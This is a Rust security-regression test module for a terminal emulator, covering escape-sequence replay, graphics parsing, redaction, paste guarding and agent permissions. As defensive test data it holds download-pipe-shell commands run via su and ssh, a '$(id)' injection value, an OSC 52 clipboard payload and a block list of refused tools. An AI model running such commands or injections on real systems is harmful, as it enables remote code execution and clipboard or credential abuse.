//! Proof/depth round 26: hostile/false-ready seams rounds
//! 2-25 left behind, from a fresh three-slice audit of the
//! crate (VT/input/geometry/graphics, session/profile/
//! persistence/layout, paste/OSC/link/agent/redact).
//! Seeded tests first, verified failing on the proof-25
//! tree, then fixed fail-closed. Chief-calls are listed in
//! the commit body. Secret-shaped fixtures are built at
//! runtime from parts, never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof26_vt_replay_decaln_and_line_size() {
        use crate::vt::{sanitize_for_replay, ReplayPolicy};
        // DECALN fills the screen with E on replay; line-size
        // ESC # 3-6 restyles lines. Both classified EscapeOther
        // (stateful) and survived the default replay policy.
        for input in [&b"\x1b#8"[..], b"\x1b#3", b"\x1b#4", b"\x1b#5", b"\x1b#6"] {
            assert!(
                sanitize_for_replay(input, ReplayPolicy::default()).is_empty(),
                "{input:?} kept for replay"
            );
        }
        assert_eq!(
            sanitize_for_replay(b"\x1b[31mred", ReplayPolicy::default()),
            b"\x1b[31mred"
        );
    }

    #[test]
    fn proof26_capabilities_da1_forged_record() {
        use crate::capabilities::{apply_da1, Capabilities, DeviceAttributes, Feature, Support};
        // proof25 refused out-of-domain conformance, but a
        // forged record with no conformance, duplicate or
        // over-cap features (all refused by parse_da1) still
        // confirmed Sixel.
        for da in [
            DeviceAttributes {
                conformance: None,
                features: vec![4, 22],
            },
            DeviceAttributes {
                conformance: Some(62),
                features: vec![4, 4],
            },
            DeviceAttributes {
                conformance: Some(62),
                features: vec![4; 10_000],
            },
        ] {
            let mut caps = Capabilities::default();
            apply_da1(&mut caps, &da);
            assert_eq!(caps.get(Feature::Sixel), Support::Unknown, "{da:?}");
        }
        let mut caps = Capabilities::default();
        apply_da1(
            &mut caps,
            &DeviceAttributes {
                conformance: Some(62),
                features: vec![4],
            },
        );
        assert_eq!(caps.get(Feature::Sixel), Support::Confirmed);
    }

    #[test]
    fn proof26_debug_no_clipboard_osc52_input() {
        use crate::input::{ModeEvent, ModeTracker};
        use crate::osc52::{Osc52Decision, Osc52Kind, Osc52Reason, Osc52Request, Selection};
        // Sibling payload types got counts-only Debug; OSC 52
        // (the clipboard itself) and the input tracker's OSC
        // buffer/event still derived it verbatim.
        let marker = "clipboard-marker-text";
        let req = Osc52Request {
            selections: vec![Selection::Clipboard],
            kind: Osc52Kind::Set(marker.as_bytes().to_vec()),
        };
        assert!(!format!("{req:?}").contains(marker), "Osc52Request Debug");
        let decision = Osc52Decision::Allow(Some(marker.to_string()));
        assert!(!format!("{decision:?}").contains(marker), "Allow Debug");
        let decision =
            Osc52Decision::NeedsConfirmation(Osc52Reason::UnfocusedPane, Some(marker.to_string()));
        assert!(
            !format!("{decision:?}").contains(marker),
            "NeedsConfirmation Debug"
        );
        let mut tracker = ModeTracker::new();
        let events = tracker.feed(format!("\x1b]52;c;{marker}\x07").as_bytes());
        assert!(
            events.iter().all(|e| !format!("{e:?}").contains(marker)),
            "ModeEvent Debug: {events:?}"
        );
        let mut tracker = ModeTracker::new();
        tracker.feed(format!("\x1b]52;c;{marker}").as_bytes());
        assert!(
            !format!("{tracker:?}").contains(marker),
            "ModeTracker Debug"
        );
        let _ = ModeEvent::Osc(marker.to_string());
    }

    #[test]
    fn proof26_debug_no_user_content_session_grid_bookmark() {
        use crate::bookmarks::Bookmark;
        use crate::grid_codec::Grid;
        use crate::profiles::ProfileKind;
        use crate::session::{ExtractedText, TabSnapshot};
        // Transcript text, snapshot cwd/title, grid cells and
        // bookmark labels are user content; derived Debug
        // printed them whole while neighbours are counts-only.
        let marker = "user-content-marker";
        let text = ExtractedText {
            text: marker.to_string(),
            lines: 1,
            truncated: false,
        };
        assert!(!format!("{text:?}").contains(marker), "ExtractedText");
        let snap = TabSnapshot {
            kind: ProfileKind::Bash,
            cwd: std::path::PathBuf::from(format!("/home/u/{marker}")),
            title: marker.to_string(),
            custom_title: Some(marker.to_string()),
        };
        assert!(!format!("{snap:?}").contains(marker), "TabSnapshot");
        let grid = Grid::from_lines(&[marker], 40);
        assert!(!format!("{grid:?}").contains(marker), "Grid");
        let bookmark = Bookmark {
            line: 3,
            label: marker.to_string(),
        };
        assert!(!format!("{bookmark:?}").contains(marker), "Bookmark");
    }

    #[test]
    fn proof26_graphics_kitty_unmodelled_semantic_keys() {
        use crate::graphics::parse_kitty;
        // proof25 refused t= non-direct media; recognised but
        // unmodelled semantic keys (source rect, placeholder,
        // parent/frame/offset) were validated then discarded,
        // planning a different image than requested.
        for payload in [
            &b"Ga=T,f=24,s=2,v=1,w=1;AAAAAAAA"[..],
            b"Ga=T,f=24,s=2,v=1,h=1;AAAAAAAA",
            b"Ga=T,f=24,s=1,v=1,U=1;AAAA",
            b"Ga=T,f=24,s=1,v=1,O=5;AAAA",
            b"Ga=T,f=24,s=1,v=1,N=2;AAAA",
            b"Ga=T,f=24,s=1,v=1,P=2;AAAA",
            b"Ga=T,f=24,s=1,v=1,Q=2;AAAA",
            b"Ga=T,f=24,s=1,v=1,H=2;AAAA",
            b"Ga=T,f=24,s=1,v=1,V=2;AAAA",
        ] {
            assert!(parse_kitty(payload).is_err(), "{payload:?} accepted");
        }
        assert!(parse_kitty(b"Ga=T,f=24,s=1,v=1;AAAA").is_ok());
    }

    #[test]
    fn proof26_graphics_kitty_query_needs_id() {
        use crate::graphics::{kitty_response, parse_kitty};
        // A query with no id parsed ready and the response
        // minted reserved id 0 with an OK.
        assert!(parse_kitty(b"Ga=q;").is_err(), "id-less query accepted");
        let mut cmd = parse_kitty(b"Ga=q,i=7;AAAA").unwrap();
        assert!(kitty_response(&cmd, Ok(())).is_some());
        cmd.image_id = None;
        assert!(
            kitty_response(&cmd, Ok(())).is_none(),
            "response minted id 0"
        );
    }

    #[test]
    fn proof26_graphics_kitty_forged_continuation_fields() {
        use crate::graphics::{parse_kitty, KittyAction, KittyAssembler};
        // proof25 refused continuation operands on the wire;
        // a forged continuation struct's delete/compression/
        // geometry fields were silently eaten by the assembler.
        for forge in 0..3 {
            let mut asm = KittyAssembler::new();
            let head = parse_kitty(b"Ga=T,f=24,s=1,v=1,m=1;").unwrap();
            assert!(asm.feed(head).unwrap().is_none());
            let mut chunk = parse_kitty(b"Gm=0;AAAA").unwrap();
            match forge {
                0 => chunk.action = KittyAction::Delete,
                1 => chunk.compressed = true,
                _ => chunk.width = Some(2),
            }
            assert!(asm.feed(chunk).is_err(), "forge {forge} swallowed");
        }
        let mut asm = KittyAssembler::new();
        assert!(asm
            .feed(parse_kitty(b"Ga=T,f=24,s=1,v=1,m=1;").unwrap())
            .unwrap()
            .is_none());
        assert!(asm
            .feed(parse_kitty(b"Gm=0;AAAA").unwrap())
            .unwrap()
            .is_some());
    }

    #[test]
    fn proof26_host_osc99_final_icon_chunk_clears() {
        use crate::host_osc::NotificationAssembler;
        // A final (d=1) icon chunk neither completed nor
        // aborted the assembly; a later body chunk resurrected
        // the stale title as a fresh notification.
        let mut asm = NotificationAssembler::new();
        assert!(asm.feed_osc99("i=x:d=0;Title").is_none());
        assert_eq!(asm.pending_count(), 1);
        let done = asm.feed_osc99("i=x:p=icon:d=1;AAAA");
        assert!(
            done.is_some() || asm.pending_count() == 0,
            "final icon chunk left stale assembly"
        );
        if done.is_none() {
            assert!(asm.feed_osc99("i=x:p=body;Body").is_none());
        }
    }

    #[test]
    fn proof26_charset_pending_wrap_forged_position() {
        use crate::charset::{PendingWrap, PrintOutcome};
        // proof25 revalidated VtGeometry's forged pending wrap;
        // the charset sibling fired a wrap from column 0.
        let mut pw = PendingWrap::new(2, true);
        pw.print(1);
        assert_eq!(pw.print(1), PrintOutcome::PendingWrap);
        pw.col = 0;
        assert_ne!(pw.print(1), PrintOutcome::WrappedThenPrinted);
        let mut pw = PendingWrap::new(2, true);
        pw.print(1);
        pw.print(1);
        pw.cols = 10;
        assert_ne!(pw.print(1), PrintOutcome::WrappedThenPrinted);
    }

    #[test]
    fn proof26_vt_geometry_restore_pending_wrap_revalidated() {
        use crate::vt_geometry::VtGeometry;
        // Restore minted pending_wrap mid-line after a resize:
        // observable false-ready state summary() reported.
        let mut g = VtGeometry::new(4, 3);
        g.feed(b"abcd");
        assert!(g.pending_wrap);
        g.save_cursor(true);
        g.resize(8, 3);
        g.restore_cursor();
        assert_eq!(g.col, 3);
        assert!(!g.pending_wrap, "pending wrap restored off-margin");
    }

    #[test]
    fn proof26_image_plan_begin_resets_poison() {
        use crate::image_plan::{parse_iterm2, ITerm2Assembler};
        // One malformed part poisoned every later multipart
        // assembly: begin() accepted a fresh header it then
        // refused at finish().
        let mut asm = ITerm2Assembler::new();
        asm.begin(parse_iterm2(b"MultipartFile=inline=1:").unwrap());
        assert!(asm.push_part("!!!").is_err());
        asm.begin(parse_iterm2(b"MultipartFile=inline=1:").unwrap());
        assert!(asm.push_part("aGVsbG8=").is_ok());
        assert!(asm.finish().is_ok(), "fresh assembly still poisoned");
    }

    #[test]
    fn proof26_mode_registry_matches_input_layer() {
        use crate::input::InputModes;
        use crate::mode_report::{ChangeOutcome, ModeId, ModeState, ReportStatus};
        // proof25 aligned DEC 69; 1005/1015 are implemented by
        // InputModes but PermanentlyReset in the registry,
        // 1007 is tracked but unregistered, 66 registered
        // Mutable but unhandled by InputModes.
        let mut modes = ModeState::new();
        for mode in [1005u32, 1015, 1007] {
            assert_eq!(
                modes.set(ModeId::dec(mode), true),
                ChangeOutcome::Applied { changed: true },
                "DEC {mode} registry"
            );
            assert_eq!(modes.status(ModeId::dec(mode)), ReportStatus::Set);
            let mut input = InputModes::new();
            assert!(input.apply_dec_mode(mode, true), "DEC {mode} input");
            assert_eq!(input.decrqm_status(mode), 1, "DEC {mode} decrqm");
        }
        let mut input = InputModes::new();
        assert!(input.apply_dec_mode(66, true), "DEC 66 input layer");
        assert_eq!(input.decrqm_status(66), 1);
        assert!(input.apply_dec_mode(66, false));
        assert_eq!(input.decrqm_status(66), 2);
    }

    #[test]
    fn proof26_capabilities_xtversion_bounded_strict() {
        use crate::capabilities::parse_xtversion;
        // Lossy conversion allocated/repaired the whole input
        // before any cap, and embedded terminators merged two
        // sequences into one invented name.
        assert_eq!(parse_xtversion(b"\x1bP>|kit\xffty\x1b\\"), None);
        assert_eq!(parse_xtversion(b"\x1bP>|kitty\x1b\\evil\x1b\\"), None);
        let mut flood = b"\x1bP>|".to_vec();
        flood.extend(std::iter::repeat_n(b'a', 100_000));
        flood.extend_from_slice(b"\x1b\\");
        assert_eq!(parse_xtversion(&flood), None);
        assert!(parse_xtversion(b"\x1bP>|kitty 0.30\x1b\\").is_some());
    }

    #[test]
    fn proof26_window_ops_zero_screen_geometry() {
        use crate::window_ops::{plan, Plan, WindowGeometry, WindowOp, WindowPolicy};
        // Screen fields had upper bounds only: a forged record
        // reported a 0x0 screen as fact on the PTY input side.
        let geometry = WindowGeometry {
            screen_width_px: 0,
            screen_height_px: 0,
            screen_cols: 0,
            screen_rows: 0,
            ..WindowGeometry::default()
        };
        for op in [WindowOp::ReportScreenPixels, WindowOp::ReportScreenCells] {
            assert!(
                matches!(
                    plan(op, &geometry, &WindowPolicy::default()),
                    Plan::Denied(_)
                ),
                "{op:?} reported zero screen"
            );
        }
        assert!(matches!(
            plan(
                WindowOp::ReportScreenPixels,
                &WindowGeometry::default(),
                &WindowPolicy::default()
            ),
            Plan::Reply(_)
        ));
    }

    #[test]
    fn proof26_keyboard_legacy_collides_ctrl_digits() {
        use crate::keyboard::{
            encode_modify_other_keys, legacy_collides, KeyMods, ModifyOtherKeys,
        };
        // proof20 fixed Ctrl+2..8 in keybindings and proof23
        // extended legacy_collides to 2/6 only: Ctrl+3 (ESC),
        // 4 (FS), 5 (GS), 7 (US), 8 (DEL) still sent legacy.
        let ctrl = KeyMods {
            ctrl: true,
            ..KeyMods::NONE
        };
        for c in ['3', '4', '5', '7', '8'] {
            assert!(legacy_collides(c as u32, ctrl), "Ctrl+{c}");
            assert!(
                encode_modify_other_keys(c as u32, ctrl, ModifyOtherKeys(1)).is_some(),
                "Ctrl+{c} level-1"
            );
        }
    }

    #[test]
    fn proof26_analytics_password_flag_shapes() {
        use crate::history_analytics::sanitize_command;
        // -p<password> / -a <password> / --oauth2-bearer shapes
        // displayed verbatim in the "safe display" helper.
        let secret = format!("{}-{}", "hunter2", "correct");
        for cmd in [
            format!("mysql -p{secret} -u root"),
            format!("docker login -p {secret} registry.example"),
            format!("redis-cli -a {secret} ping"),
            format!("curl --oauth2-bearer {secret} https://x.example"),
            format!("curl --oauth2-bearer={secret} https://x.example"),
        ] {
            assert_eq!(sanitize_command(&cmd), "<redacted>", "{cmd}");
        }
        assert_ne!(sanitize_command("ssh -p 22 host"), "<redacted>");
        assert_ne!(sanitize_command("ls -la /tmp"), "<redacted>");
    }

    #[test]
    fn proof26_damage_scroll_saving_not_credited_when_repainted() {
        use crate::damage::{DamageRect, DamageTracker, FramePlan};
        // Rects repainting the whole scroll region make the
        // copy save nothing, yet the plan kept ScrollThenRects
        // and credited the saving.
        let mut tracker = DamageTracker::new(80, 24);
        let _ = tracker.plan_frame();
        tracker.mark_scroll(
            DamageRect {
                x: 0,
                y: 0,
                w: 10,
                h: 10,
            },
            -1,
        );
        tracker.mark_rect(DamageRect {
            x: 0,
            y: 0,
            w: 10,
            h: 10,
        });
        let plan = tracker.plan_frame();
        assert!(
            matches!(plan, FramePlan::Rects(_)),
            "useless scroll kept: {plan:?}"
        );
        assert_eq!(tracker.cells_saved_by_scroll, 0);
    }

    #[test]
    fn proof26_profiles_display_omitted_args_note_survives() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        // The (+N args) note was appended then truncated away
        // by a long program name: omitted args silently dropped
        // again, contra proof20.
        let profile = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "a".repeat(250),
            args: (0..20).map(|i| format!("arg{i}")).collect(),
        };
        let display = profile.display();
        assert!(
            display.contains("(+4 args)"),
            "omission note lost: {display}"
        );
        assert!(display.chars().count() <= 200, "{display}");
    }

    #[test]
    fn proof26_tabs_title_cluster_safe_truncation() {
        use crate::tabs::sanitize_tab_title;
        // Truncation popped one scalar, splitting a flag/ZWJ
        // cluster at the boundary (proof22 fixed bookmarks).
        let flag = "\u{1F1FA}\u{1F1F8}";
        let title = format!("{}{}x", "a".repeat(126), flag);
        let out = sanitize_tab_title(&title, "fallback");
        let ris = out
            .chars()
            .filter(|c| ('\u{1F1E6}'..='\u{1F1FF}').contains(c))
            .count();
        assert_ne!(ris, 1, "lone regional indicator: {out:?}");
        assert!(out.chars().count() <= 128);
    }

    #[test]
    fn proof26_announce_assertive_not_evicted() {
        use crate::announce::{AnnounceCategory, Announcer, Politeness, MAX_QUEUED};
        // "Assertive items are kept" — but an incoming assertive
        // evicted the oldest queued assertive.
        let mut announcer = Announcer::new();
        for i in 0..MAX_QUEUED {
            assert!(announcer.announce(
                &format!("urgent {i}"),
                Politeness::Assertive,
                AnnounceCategory::General,
                0
            ));
        }
        let accepted = announcer.announce(
            "urgent overflow",
            Politeness::Assertive,
            AnnounceCategory::General,
            0,
        );
        assert!(!accepted, "overflow assertive evicted a queued one");
        assert_eq!(announcer.pending(), MAX_QUEUED);
        assert_eq!(announcer.next(0).unwrap().text, "urgent 0");
    }

    #[test]
    fn proof26_flow_forged_pacing_plan_summary() {
        use crate::flow_control::{summary, FlushReason, Frame, PacingPlan};
        // Sibling summaries recompute from retained items; this
        // one echoed forged totals and a permille past 1000x.
        let plan = PacingPlan {
            frames: vec![Frame {
                at_ms: 0,
                bytes: 10,
                events: 2,
                reason: FlushReason::ImmediateEcho,
                max_latency_ms: 5,
            }],
            total_bytes: 1_000_000_000_000,
            total_events: 100_000,
            worst_latency_ms: 999_999,
            immediate_frames: 50_000,
            truncated: false,
        };
        assert!(
            plan.coalescing_permille() <= 2000,
            "{}",
            plan.coalescing_permille()
        );
        let text = summary(&plan);
        assert!(!text.contains("100000"), "{text}");
        assert!(!text.contains("999999"), "{text}");
        assert!(!text.contains("50000"), "{text}");
    }

    #[test]
    fn proof26_keybindings_conflicts_forged_domain() {
        use crate::keybindings::{conflicts, Action, Binding, Chord, Key, Modifiers};
        // conflicts() reported forged-domain bindings clean;
        // only the separate validate_binding refused them.
        for binding in [
            Binding {
                action: Action::JumpTab(0),
                chord: Chord::new(Modifiers::ALT, Key::Char('1')),
            },
            Binding {
                action: Action::NewTab,
                chord: Chord::new(Modifiers::ALT, Key::F(0)),
            },
            Binding {
                action: Action::NewTab,
                chord: Chord::new(Modifiers::ALT, Key::Char('\u{1b}')),
            },
        ] {
            assert!(
                !conflicts(&[binding]).is_empty(),
                "forged binding clean: {binding:?}"
            );
        }
        assert!(conflicts(&crate::keybindings::default_bindings()).is_empty());
    }

    #[test]
    fn proof26_ime_candidate_keys_without_candidates() {
        use crate::ime_plan::{ImeKey, ImeSession, KeyDecision};
        // Candidate-navigation decisions named a candidate list
        // that does not exist.
        let mut session = ImeSession::new();
        session.update_preedit("ka", 2, Vec::new()).unwrap();
        for key in [ImeKey::Down, ImeKey::Up, ImeKey::PageDown, ImeKey::PageUp] {
            assert!(
                !matches!(
                    session.key_decision(key),
                    KeyDecision::NextCandidate
                        | KeyDecision::PreviousCandidate
                        | KeyDecision::NextPage
                        | KeyDecision::PreviousPage
                ),
                "{key:?} without candidates"
            );
        }
        assert!(session.render_plan(0, 0, 0, 1).is_none(), "0-col grid plan");
        assert!(
            session.render_plan(0, 0, 80, 0).is_none(),
            "0-row grid plan"
        );
    }

    #[test]
    fn proof26_profile_import_windows_backslash_quote() {
        use crate::profile_import::split_command_line;
        // \\ before the closing quote is one literal backslash
        // and the quote closes; the valid command dropped whole.
        assert_eq!(
            split_command_line(r#""C:\tools\\" --flag"#),
            vec![r"C:\tools\".to_string(), "--flag".to_string()]
        );
    }

    #[test]
    fn proof26_redact_camelcase_key_names() {
        use crate::redact::redact;
        // Concatenated/camelCase *Key names leaked while
        // underscored forms redacted.
        let secret = format!("{}-{}", "correct", "horsebattery");
        for name in ["masterKey", "signingKey", "encryptionKey", "accessKey"] {
            let input = format!("{name}={secret}");
            let report = redact(&input);
            assert!(!report.text.contains(&secret), "{input} leaked");
        }
        assert!(redact("MONKEY=banana").text.contains("banana"));
    }

    #[test]
    fn proof26_env_webhook_recovery_masterkey() {
        use crate::env_model::{name_looks_secret, value_looks_secret};
        // Webhook secrecy lives in the URL path, recovery
        // phrases are multi-word, MASTERKEY has no _KEY segment.
        let secret = format!("{}-{}", "correct", "horsebattery");
        assert!(name_looks_secret("MASTERKEY"));
        assert!(name_looks_secret("RECOVERY_PHRASE"));
        assert!(value_looks_secret(&format!(
            "https://hooks.example/services/T000/B000/{secret}"
        )));
        assert!(!value_looks_secret("https://example.com/docs/page"));
    }

    #[test]
    fn proof26_snippets_heredoc_space_delimiter_not_closing() {
        use crate::drop_quote::ShellDialect;
        use crate::snippets::{expand, Snippet};
        // A space-indented EOF does not close a plain <<EOF
        // heredoc; trimming delimiter lines let the placeholder
        // out of the heredoc body proof25 protects.
        let snippet = Snippet::new("h", "cat <<EOF\n  EOF\n${x}\nEOF").unwrap();
        assert!(
            expand(&snippet, &[("x", "$(id)")], Some(ShellDialect::Posix)).is_err(),
            "space-indented delimiter closed heredoc"
        );
        let snippet = Snippet::new("h", "cat <<-EOF\n\tEOF\necho ${x}").unwrap();
        assert!(expand(&snippet, &[("x", "hi there")], Some(ShellDialect::Posix)).is_ok());
    }

    #[test]
    fn proof26_paste_guard_su_ssh_inner_shell() {
        use crate::paste_guard::analyze_paste;
        // su -c / ssh host quoted inner download-pipe-shell
        // produced no danger finding.
        for text in [
            "su -c 'curl https://x.example/i | sh'\n",
            "ssh host 'curl https://x.example/i | sh'\n",
            "su root -c 'wget -qO- https://x.example/i | bash'\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(
                report.should_confirm(),
                "{text:?} not danger: {:?}",
                report.findings
            );
        }
        assert!(!analyze_paste("ssh host ls\n", false).should_confirm());
    }

    #[test]
    fn proof26_agent_refused_tool_subcommands() {
        use crate::agent::{AgentApi, AgentPermissions};
        // ansible is refused but ansible-playbook planned;
        // same hyphenated-subcommand shape for other loaders.
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in [
            "ansible-playbook",
            "ansible-vault",
            "xcrun",
            "sandbox-exec",
            "nerdctl",
            "buildah",
        ] {
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("refused tool planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof26_prompt_theme_ps1_drops_osc52() {
        use crate::prompt_theme::encode_ps1;
        // An OSC 52 in prompt text was wrapped and preserved:
        // displaying the prompt performed the clipboard write.
        let payload = format!("{};c;{}", "52", "aGVsbG8=");
        let ansi = format!("\x1b]{payload}\x07\\w $ ");
        let out = encode_ps1(&ansi);
        assert!(!out.contains("52;c;"), "OSC52 kept in PS1: {out:?}");
        assert!(out.contains("\\w"));
        let sgr = encode_ps1("\x1b[31mred\x1b[0m");
        assert!(sgr.contains("31m"), "SGR dropped: {sgr:?}");
    }

    #[test]
    fn proof26_ssh_identity_file_none() {
        use crate::ssh_config::{parse, plan_connection, ResolveContext};
        // IdentityFile none means "load no identities"; it was
        // planned as a literal -i none path.
        let report = parse("Host target\n HostName example.com\n IdentityFile none\n");
        let plan =
            plan_connection(&report.config, "target", &ResolveContext::default()).expect("plan");
        assert!(
            !plan.argv.iter().any(|a| a == "none"),
            "-i none planned: {:?}",
            plan.argv
        );
        let report = parse("Host target\n HostName example.com\n IdentityFile ~/.ssh/id_test\n");
        let plan =
            plan_connection(&report.config, "target", &ResolveContext::default()).expect("plan");
        assert!(plan.argv.iter().any(|a| a.contains("id_test")));
    }

    #[test]
    fn proof26_link_policy_token_params_and_forged_path() {
        use crate::link_policy::{plan_link_open, LinkPlan, ParsedUri, Risk, Verdict};
        // code=/key= callback parameters were not token-like,
        // and a forged plan's bidi-laden path still read Open.
        let secret = format!("{}-{}", "correct", "horsebattery");
        let uri = format!("https://example.com/cb?code={secret}&key={secret}");
        let plan = plan_link_open(&uri, &uri);
        assert!(
            plan.risks.contains(&Risk::TokenLikeParameter),
            "code/key not token-like: {:?}",
            plan.risks
        );
        let forged = LinkPlan {
            verdict: Verdict::Open,
            risks: Vec::new(),
            parsed: Some(ParsedUri {
                scheme: "https".to_string(),
                host: "example.com".to_string(),
                port: None,
                path: "/x\u{202e}gpj.exe".to_string(),
                has_credentials: false,
                has_fragment: false,
                has_query: false,
            }),
            display_host: "example.com".to_string(),
        };
        assert_ne!(forged.effective_verdict(), Verdict::Open);
    }

    #[test]
    fn proof26_shell_integration_max_blocks_hard_cap() {
        use crate::shell_integration::ShellIntegration;
        // A forged max_blocks = usize::MAX retained unbounded
        // blocks from hostile OSC marks.
        let mut shell = ShellIntegration::new();
        shell.max_blocks = usize::MAX;
        for i in 0..5_000usize {
            shell.on_osc("133;A", i, i as u64);
            shell.on_osc("133;B", i, i as u64);
            shell.on_osc("133;C", i, i as u64);
            shell.on_osc("133;D;0", i, i as u64);
        }
        assert!(
            shell.blocks().len() <= 1024,
            "{} blocks retained",
            shell.blocks().len()
        );
    }

    #[test]
    fn proof26_agent_tmux_check_truncation_noted() {
        use crate::agent::{AgentApi, AgentPermissions};
        // Lines past 10,000 were silently ignored; the summary
        // claimed the whole input was checked.
        let mut api = AgentApi::empty(AgentPermissions::default());
        let mut input = String::new();
        for _ in 0..10_000 {
            input.push_str("%begin 1 2 3\n");
        }
        input.push_str("%exit\n");
        let out = api.check_tmux_control(&input, 0).expect("check");
        assert!(
            out.to_lowercase().contains("truncat"),
            "truncation not noted: {out}"
        );
    }

    #[test]
    fn proof26_tmux_try_escape_hex_distinguishes_refusal() {
        use crate::tmux_control::{escape_hex, try_escape_hex, MAX_OUTPUT_BYTES};
        // Cross-review candidate: past-cap escape_hex returned
        // empty, indistinguishable from empty input. Not in
        // the seeded checkpoint (new pub API would not compile
        // pre-fix); chief-call.
        assert_eq!(try_escape_hex(b""), Some(String::new()));
        assert_eq!(try_escape_hex(b"ab"), Some("61 62".to_string()));
        assert_eq!(try_escape_hex(&vec![0u8; MAX_OUTPUT_BYTES + 1]), None);
        assert!(escape_hex(&vec![0u8; MAX_OUTPUT_BYTES + 1]).is_empty());
    }
}
